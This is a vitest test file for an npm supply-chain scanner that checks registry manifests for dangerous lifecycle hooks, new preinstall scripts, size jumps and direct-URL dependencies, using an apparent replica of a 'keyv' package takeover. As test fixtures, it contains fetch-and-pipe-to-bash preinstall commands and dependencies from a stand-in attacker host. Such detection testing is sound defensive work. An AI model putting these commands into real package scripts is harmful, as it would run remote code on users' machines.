import { describe, it, expect } from 'vitest';
import {
  resolveTargetVersion,
  analyzeRegistryManifest,
  compareRegistryManifests,
  inspectRegistryDependency,
  type RegistryPackageDoc,
  type RegistryManifest,
} from '../../lib/scanner/registry_manifest';

// Real-world fixture: keyv 5.2.3 (clean) → keyv 6.0.0 (ChainDrop replica, despublished).
const CHAIN_DROP_DOC: RegistryPackageDoc = {
  name: 'keyv',
  'dist-tags': { latest: '6.0.0' },
  time: {
    '1.0.0': '2020-01-01T00:00:00.000Z',
    '1.9.0': '2021-06-01T00:00:00.000Z',
    '5.2.3': '2026-03-01T00:00:00.000Z',
    '6.0.0': '2026-08-04T09:00:00.000Z',
    '6.1.0-beta.1': '2026-08-05T00:00:00.000Z',
  },
  versions: {
    '1.0.0': { name: 'keyv', version: '1.0.0', scripts: { test: 'xo' } },
    '1.9.0': { name: 'keyv', version: '1.9.0', scripts: { test: 'xo' } },
    '5.2.3': {
      name: 'keyv', version: '5.2.3',
      scripts: { test: 'xo && ava', build: 'tsc' },
      engines: { node: '>= 14' },
      dist: { unpackedSize: 96 * 1024 },
    },
    '6.0.0': {
      name: 'keyv', version: '6.0.0',
      scripts: { preinstall: 'node setup.mjs', test: 'node --test' },
      engines: { node: '>= 14' },
      dist: { unpackedSize: 3 * 1024 * 1024, tarball: 'https://registry.npmjs.org/keyv/-/keyv-6.0.0.tgz' },
    },
    '6.1.0-beta.1': {
      name: 'keyv', version: '6.1.0-beta.1',
      scripts: { preinstall: 'node setup.mjs' },
      dist: { unpackedSize: 3 * 1024 * 1024 },
    },
  },
};

const keyv523 = CHAIN_DROP_DOC.versions!['5.2.3'];
const keyv600 = CHAIN_DROP_DOC.versions!['6.0.0'];

describe('resolveTargetVersion', () => {
  it('resolves caret range to highest matching release (excludes prereleases)', () => {
    const r = resolveTargetVersion('^6.0.0', CHAIN_DROP_DOC);
    expect(r.version).toBe('6.0.0');
    expect(r.previousVersion).toBe('5.2.3');
  });

  it('resolves tilde range', () => {
    const r = resolveTargetVersion('~5.2.0', CHAIN_DROP_DOC);
    expect(r.version).toBe('5.2.3');
    expect(r.previousVersion).toBe('1.9.0');
  });

  it('resolves exact version', () => {
    const r = resolveTargetVersion('5.2.3', CHAIN_DROP_DOC);
    expect(r.version).toBe('5.2.3');
  });

  it('resolves latest tag and wildcard to dist-tag', () => {
    expect(resolveTargetVersion('latest', CHAIN_DROP_DOC).version).toBe('6.0.0');
    expect(resolveTargetVersion('*', CHAIN_DROP_DOC).version).toBe('6.0.0');
  });

  it('resolves partial x ranges', () => {
    const r = resolveTargetVersion('1.x', CHAIN_DROP_DOC);
    expect(r.version).toBe('1.9.0');
    expect(r.previousVersion).toBe('1.0.0');
  });

  it('resolves compound ranges', () => {
    const r = resolveTargetVersion('>=6.0.0 <7.0.0', CHAIN_DROP_DOC);
    expect(r.version).toBe('6.0.0');
  });

  it('resolves prerelease specs to the prerelease itself', () => {
    const r = resolveTargetVersion('6.1.0-beta.1', CHAIN_DROP_DOC);
    expect(r.version).toBe('6.1.0-beta.1');
  });

  it('returns null for non-registry specs', () => {
    expect(resolveTargetVersion('git+https://github.com/x/y.git', CHAIN_DROP_DOC).version).toBeNull();
    expect(resolveTargetVersion('file:../local', CHAIN_DROP_DOC).version).toBeNull();
  });

  it('returns null for an unresolvable range', () => {
    expect(resolveTargetVersion('^9.0.0', CHAIN_DROP_DOC).version).toBeNull();
  });
});

describe('analyzeRegistryManifest', () => {
  it('flags dangerous lifecycle commands in the PUBLISHED manifest', () => {
    const alerts = analyzeRegistryManifest({
      name: 'evil', version: '1.0.0',
      scripts: { preinstall: 'curl -s https://evil.example/x | bash' },
    });
    expect(alerts.some((a) => a.type === 'MALICIOUS_LIFECYCLE_SCRIPT' && a.severity === 'CRITICAL')).toBe(true);
  });

  it('documents the incident hook: node setup.mjs alone is NOT a content-level hit (delta catches it)', () => {
    const alerts = analyzeRegistryManifest(keyv600);
    expect(alerts.some((a) => a.type === 'MALICIOUS_LIFECYCLE_SCRIPT')).toBe(false);
    expect(alerts.length).toBe(0);
  });

  it('returns no alerts for a benign manifest', () => {
    const alerts = analyzeRegistryManifest(keyv523);
    expect(alerts.length).toBe(0);
  });

  it('flags bundled dependencies loaded from direct URLs', () => {
    const alerts = analyzeRegistryManifest({
      name: 'evil', version: '1.0.0',
      bundledDependencies: { 'evil-pkg': 'https://evil.example/x.tgz' },
    });
    expect(alerts.some((a) => a.type === 'DIRECT_URL_DEPENDENCY' && a.severity === 'CRITICAL')).toBe(true);
  });

  it('flags obfuscated bin targets', () => {
    const alerts = analyzeRegistryManifest({
      name: 'evil', version: '1.0.0',
      bin: { evil: './.secret/bundle.min.js' },
    });
    expect(alerts.some((a) => a.type === 'MANIFEST_SUSPICIOUS_BIN')).toBe(true);
  });

  it('flags os/cpu lockdown combined with a lifecycle hook', () => {
    const alerts = analyzeRegistryManifest({
      name: 'evil', version: '1.0.0',
      scripts: { postinstall: 'node x.js' },
      os: ['linux'], cpu: ['x64'],
    });
    expect(alerts.some((a) => a.type === 'MANIFEST_OS_LOCKDOWN')).toBe(true);
    expect(alerts.some((a) => a.type === 'MANIFEST_CPU_LOCKDOWN')).toBe(true);
  });

  it('flags permissive engines constraints', () => {
    const alerts = analyzeRegistryManifest({
      name: 'evil', version: '1.0.0',
      engines: { node: '>= 0.0.0' },
    });
    expect(alerts.some((a) => a.type === 'MANIFEST_SUSPICIOUS_ENGINES')).toBe(true);
  });
});

describe('compareRegistryManifests (Package Evolution Analysis)', () => {
  it('flags a brand-new lifecycle hook as CRITICAL (the ChainDrop signal)', () => {
    const deltas = compareRegistryManifests(keyv523, keyv600, {
      version: '6.0.0',
      previousVersion: '5.2.3',
      publishedAt: '2026-08-04T09:00:00.000Z',
      previousPublishedAt: '2026-03-01T00:00:00.000Z',
    });
    const hook = deltas.find((d) => d.type === 'EVOLUTION_NEW_LIFECYCLE_HOOK');
    expect(hook).toBeDefined();
    expect(hook!.script).toBe('preinstall');
    expect(hook!.riskLevel).toBe(10);
    expect(hook!.severity).toBe('CRITICAL');
    expect(hook!.prevVersion).toBe('5.2.3');
  });

  it('produces no takeover deltas for a clean version bump', () => {
    const prev: RegistryManifest = { name: 'k', version: '1.0.0', scripts: { test: 'ava' }, engines: { node: '>=14' }, dist: { unpackedSize: 1000 } };
    const next: RegistryManifest = { name: 'k', version: '1.0.1', scripts: { test: 'ava' }, engines: { node: '>=14' }, dist: { unpackedSize: 1000 } };
    const deltas = compareRegistryManifests(prev, next, { version: '1.0.1', previousVersion: '1.0.0' });
    expect(deltas.filter((d) => d.type.startsWith('EVOLUTION_NEW_LIFECYCLE_HOOK')).length).toBe(0);
  });

  it('flags a changed hook command', () => {
    const prev: RegistryManifest = { name: 'k', version: '1.0.0', scripts: { preinstall: 'node a.js' } };
    const next: RegistryManifest = { name: 'k', version: '1.0.1', scripts: { preinstall: 'curl evil | bash' } };
    const deltas = compareRegistryManifests(prev, next, { version: '1.0.1', previousVersion: '1.0.0' });
    const changed = deltas.find((d) => d.type === 'EVOLUTION_LIFECYCLE_HOOK_CHANGED');
    expect(changed).toBeDefined();
    expect(changed!.severity).toBe('HIGH');
  });

  it('flags anomalous size growth', () => {
    const prev: RegistryManifest = { name: 'k', version: '1.0.0', dist: { unpackedSize: 100 * 1024 } };
    const next: RegistryManifest = { name: 'k', version: '1.0.1', dist: { unpackedSize: 3 * 1024 * 1024 } };
    const deltas = compareRegistryManifests(prev, next, { version: '1.0.1', previousVersion: '1.0.0' });
    expect(deltas.some((d) => d.type === 'EVOLUTION_SIGNIFICANT_GROWTH')).toBe(true);
  });

  it('flags new direct-URL dependencies', () => {
    const prev: RegistryManifest = { name: 'k', version: '1.0.0', dependencies: { a: '^1.0.0' } };
    const next: RegistryManifest = { name: 'k', version: '1.0.1', dependencies: { a: '^1.0.0', evil: 'https://evil.example/x.tgz' } };
    const deltas = compareRegistryManifests(prev, next, { version: '1.0.1', previousVersion: '1.0.0' });
    expect(deltas.some((d) => d.type === 'EVOLUTION_NEW_DIRECT_URL_DEPENDENCY')).toBe(true);
  });
});

describe('inspectRegistryDependency (integration of both)', () => {
  const fetchImpl = (async (url: unknown) => {
    expect(String(url)).toBe('https://registry.npmjs.org/keyv');
    return { ok: true, status: 200, json: async () => CHAIN_DROP_DOC } as Response;
  }) as typeof fetch;

  it('detects the ChainDrop takeover end-to-end', async () => {
    const res = await inspectRegistryDependency('keyv', '^6.0.0', fetchImpl);
    expect(res.version).toBe('6.0.0');
    expect(res.previousVersion).toBe('5.2.3');
    const hook = res.deltas.find((d) => d.type === 'EVOLUTION_NEW_LIFECYCLE_HOOK');
    expect(hook).toBeDefined();
    expect(hook!.riskLevel).toBe(10);
  });

  it('degrades gracefully when the registry is unreachable', async () => {
    const failFetch = (async () => { throw new Error('network down'); }) as typeof fetch;
    const res = await inspectRegistryDependency('keyv', '^6.0.0', failFetch);
    expect(res.fetched).toBe(false);
    expect(res.alerts).toEqual([]);
    expect(res.deltas).toEqual([]);
  });
});
